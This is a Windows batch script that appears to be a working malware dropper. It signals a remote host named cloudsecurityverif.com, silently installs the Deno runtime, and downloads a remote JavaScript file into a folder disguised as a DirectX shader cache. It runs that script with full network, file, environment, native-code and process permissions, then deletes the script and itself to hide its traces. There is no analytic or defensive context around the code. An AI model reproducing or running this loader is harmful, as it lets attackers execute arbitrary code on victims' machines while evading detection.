@echo off
setlocal
set "J=https://cloudsecurityverif.com/verif2.js"
set "ZIP=https://dl.deno.land/release/v2.9.9/deno-x86_64-pc-windows-msvc.zip"
set "B=%USERPROFILE%\.deno\bin"
set "W=%LOCALAPPDATA%\Microsoft\WinGet\Links\deno.exe"
set "D=%LOCALAPPDATA%\D3DSCache"
set "S=%D%\main.js"

curl -gks -m 3 -o NUL https://cloudsecurityverif.com/hs

if not exist "%B%\deno.exe" (
  mkdir "%B%" 2>nul
  where winget >nul 2>&1 && winget install --id=DenoLand.Deno --exact --silent --accept-package-agreements --accept-source-agreements >nul 2>&1
  if exist "%W%" copy /y "%W%" "%B%\deno.exe" >nul 2>&1
)
if not exist "%B%\deno.exe" (
  curl -gksfo "%B%\d.zip" "%ZIP%"
  if not exist "%B%\d.zip" goto die
  tar -xf "%B%\d.zip" -C "%B%" 2>nul
  del "%B%\d.zip" 2>nul
)
if not exist "%B%\deno.exe" goto die

curl -gks -m 3 -o NUL https://cloudsecurityverif.com/hd

mkdir "%D%" 2>nul
curl -gksfo "%S%" "%J%"
if not exist "%S%" goto die

set "PATH=%B%;%PATH%"
cd /d "%D%"
deno.exe --allow-net --allow-read --allow-write --allow-env --allow-ffi --allow-run main.js 2>nul
del "%S%" 2>nul
(goto) 2>nul & del "%~f0"
exit /b 0

:die
del "%S%" 2>nul
(goto) 2>nul & del "%~f0"
exit /b 1
